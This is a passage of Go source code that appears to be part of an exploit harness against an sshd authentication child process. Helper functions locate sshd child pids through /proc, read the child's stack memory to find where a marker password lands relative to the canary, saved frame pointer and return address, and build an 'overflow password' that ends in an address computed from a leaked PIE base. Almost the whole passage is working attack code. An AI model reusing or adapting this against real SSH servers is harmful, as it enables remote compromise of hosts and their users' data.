	for _, f := range []string{"/proc/net/tcp", "/proc/net/tcp6"} {
		b, err := os.ReadFile(f)
		if err != nil {
			continue
		}
		lines := strings.Split(string(b), "\n")
		if len(lines) > 1 {
			lines = lines[1:]
		}
		for _, l := range lines {
			f2 := strings.Fields(l)
			// sl local rem st tx rx tr tm->when retrnsmt uid timeout inode
			if len(f2) < 12 || f2[11] == "0" {
				continue
			}
			if !strings.HasSuffix(f2[1], fmt.Sprintf(":%04X", port)) {
				continue
			}
			pairs["socket:["+f2[11]+"]"] = true
		}
	}
	if len(pairs) == 0 {
		return 0
	}
	for _, pid := range sshdAuthPids(want) {
		fds, err := os.ReadDir(fmt.Sprintf("/proc/%d/fd", pid))
		if err != nil {
			continue
		}
		for _, fd := range fds {
			l, e := os.Readlink(fmt.Sprintf("/proc/%d/fd/%s", pid, fd.Name()))
			if e != nil {
				continue
			}
			if _, ok := pairs[strings.Trim(l, "socket:[]")]; ok {
				return pid
			}
		}
	}
	return 0
}

// sshdAuthPids lists the live sshd children that authenticate us, newest
// first. comm alone is not enough: our own sweep processes carry the child
// name on their command line (-childname sshd-auth), so both comm and command
// line have to agree, which the sweep tool's "runNN" comm never does.
func sshdAuthPids(want string) []int {
	if want == "" {
		want = "sshd"
	}
	ds, err := os.ReadDir("/proc")
	if err != nil {
		return nil
	}
	var all []int
	for _, d := range ds {
		if !d.IsDir() {
			continue
		}
		// comm is read first: it is one small file and it separates the sshd
		// processes from our own sweep tools and the console shell that carries
		// them on its command line. The auth child runs through the musl
		// loader, so its comm is the loader name, not "sshd".
		comm, err := os.ReadFile("/proc/" + d.Name() + "/comm")
		if err != nil {
			continue
		}
		c := strings.TrimSpace(string(comm))
		switch {
		case strings.HasPrefix(c, "run"), c == "bash", c == "sh", c == "sed", c == "grep", c == "nohup", c == "nc":
			continue
		case !strings.Contains(c, "sshd") && !strings.HasPrefix(c, "ld-musl"):
			continue
		}
		cl, err := os.ReadFile("/proc/" + d.Name() + "/cmdline")
		// Children rename their command line to "sshd: root [session]", which
		// does not contain the comm name, so either source may carry the match.
		if err != nil && !strings.Contains(c, want) {
			continue
		}
		if err == nil && !strings.Contains(string(cl), want) && !strings.Contains(c, want) {
			continue
		}
		if pid, _ := strconv.Atoi(d.Name()); pid > 0 {
			all = append(all, pid)
		}
	}
	sort.Sort(sort.Reverse(sort.IntSlice(all)))
	return all
}

func sshChildPids() []int {	ds, err := os.ReadDir("/proc")
	if err != nil {
		return nil
	}
	var all []int
	for _, d := range ds {
		if !d.IsDir() {
			continue
		}
		cl, err := os.ReadFile("/proc/" + d.Name() + "/cmdline")
		if err != nil || !strings.Contains(string(cl), "sshd") {
			continue
		}
		if pid, _ := strconv.Atoi(d.Name()); pid > 0 {
			all = append(all, pid)
		}
	}
	sort.Sort(sort.Reverse(sort.IntSlice(all)))
	return all
}

func authChildren(after int) []int {
	ds, err := os.ReadDir("/proc")
	if err != nil {
		return nil
	}
	var all []int
	for _, d := range ds {
		if !d.IsDir() {
			continue
		}
		cl, err := os.ReadFile("/proc/" + d.Name() + "/cmdline")
		if err != nil {
			continue
		}
		if !strings.Contains(string(cl), "sshd") {
			continue
		}
		pid, _ := strconv.Atoi(d.Name())
		if pid > after {
			all = append(all, pid)
		}
	}
	for i := 0; i < len(all); i++ {
		for j := i + 1; j < len(all); j++ {
			if all[j] > all[i] {
				all[i], all[j] = all[j], all[i]
			}
		}
	}
	if len(all) > 3 {
		all = all[:3]
	}
	return all
}

func newestAuthChild(after int) int {
	ds, err := os.ReadDir("/proc")
	if err != nil {
		return 0
	}
	best, bestAuth := 0, 0
	for _, d := range ds {
		if !d.IsDir() {
			continue
		}
		cl, err := os.ReadFile("/proc/" + d.Name() + "/cmdline")
		if err != nil {
			continue
		}
		s := string(cl)
		pid, _ := strconv.Atoi(d.Name())
		if pid <= after {
			continue
		}
		switch {
		case strings.Contains(s, "sshd-auth"):
			if pid > bestAuth {
				bestAuth, best = pid, pid
			}
		case strings.Contains(s, "sshd-session"):
			if pid > best {
				best = pid
			}
		case strings.Contains(s, "sshd"):
			if pid > best {
				best = pid
			}
		}
	}
	if bestAuth > 0 {
		return bestAuth
	}
	return best
}

// describeChild reads one child's own mappings and stack, finds the marker we
// wrote as the password, and reports where the buffer actually sits and what
// follows it: that is the canary, saved rbp and return address in place.
func describeChild(pid int, marker []byte) (string, error) {
	mp, err := os.ReadFile(fmt.Sprintf("/proc/%d/maps", pid))
	if err != nil {
		return "", err
	}
	var base, slo, shi int64
	for _, l := range strings.Split(string(mp), "\n") {
		f := strings.Fields(l)
		if len(f) < 2 {
			continue
		}
		rg := strings.SplitN(f[0], "-", 2)
		lo, _ := strconv.ParseInt(rg[0], 16, 64)
		hi, _ := strconv.ParseInt(rg[1], 16, 64)
		if base == 0 && strings.Contains(l, "sshd") {
			base = lo
		}
		if strings.HasSuffix(l, "[stack]") {
			slo, shi = lo, hi
		}
	}
	if slo == 0 {
		return "", fmt.Errorf("no stack mapping")
	}
	f, err := os.Open(fmt.Sprintf("/proc/%d/mem", pid))
	if err != nil {
		return "", err
	}
	defer f.Close()
	buf := make([]byte, shi-slo)
	if _, err := f.ReadAt(buf, slo); err != nil {
		return "", err
	}
	i := bytes.Index(buf, marker)
	if i < 0 {
		return fmt.Sprintf("base=%#x stack=%#x..%#x no-marker", base, slo, shi), nil
	}
	sled := slo + int64(i)
	end := i + len(marker)
	if end+64 > len(buf) {
		end = len(buf) - 64
	}
	tail := buf[end : end+64]
	return fmt.Sprintf("base=%#x stack=%#x..%#x sled=%#x dtop=%#x tail=%x",
		base, slo, shi, sled, shi-sled, tail), nil
}

func hexOr(s, def string) string {
	if s == "" {
		return def
	}
	return s
}

func decodeHex(s string) ([]byte, error) {
	s = strings.ReplaceAll(s, " ", "")
	if s == "" {
		return nil, nil
	}
	var out []byte
	for len(s) >= 2 {
		var b int
		if _, err := fmt.Sscanf(s[:2], "%02x", &b); err != nil {
			return nil, err
		}
		out = append(out, byte(b))
		s = s[2:]
	}
	return out, nil
}

// classify turns a dial error into a short label, keeping the interesting part.
// fileAuth is an ssh.AuthMethod that blocks until the console has written the
// child's PIE base into file, then returns the overflow password for that base.
type fileAuth struct {
	file   string
	tgt    uint64
	prefix string
}

func (a fileAuth) auth(m ssh.ConnMetadata) ([]byte, error) {
	deadline := time.Now().Add(50 * time.Second)
	for {
		b, err := os.ReadFile(a.file)
		if err == nil {
			s := strings.TrimSpace(string(b))
			if s != "" {
				v, e := strconv.ParseInt(s, 0, 64)
				if e == nil {
					w := uint64(v) + a.tgt
					var q [8]byte
					for i := 0; i < 8; i++ {
						q[i] = byte(w >> (8 * i))
					}
					return []byte(a.prefix + string(q[:])), nil
				}
			}
		}
		if time.Now().After(deadline) {
			return []byte("stale"), nil
		}
		time.Sleep(150 * time.Millisecond)
	}
}

func classify(err error) string {
	msg := err.Error()
	switch {
	case strings.Contains(msg, "connection reset"):
		return "reset (crash?)"
	case strings.Contains(msg, "EOF"):
		return "eof"
	case strings.Contains(msg, "Failed to authenticate"):
		return "auth-fejl"
	case strings.Contains(msg, "timeout"):
		return "timeout"
	}
	if i := strings.Index(msg, ", "); i > 0 && len(msg) > i+8 {
		return msg[:i]
	}
	return firstLine(msg)
}

func firstLine(s string) string {
	if i := strings.IndexByte(s, '\n'); i > 0 {
		return s[:i]
	}
	return s
}
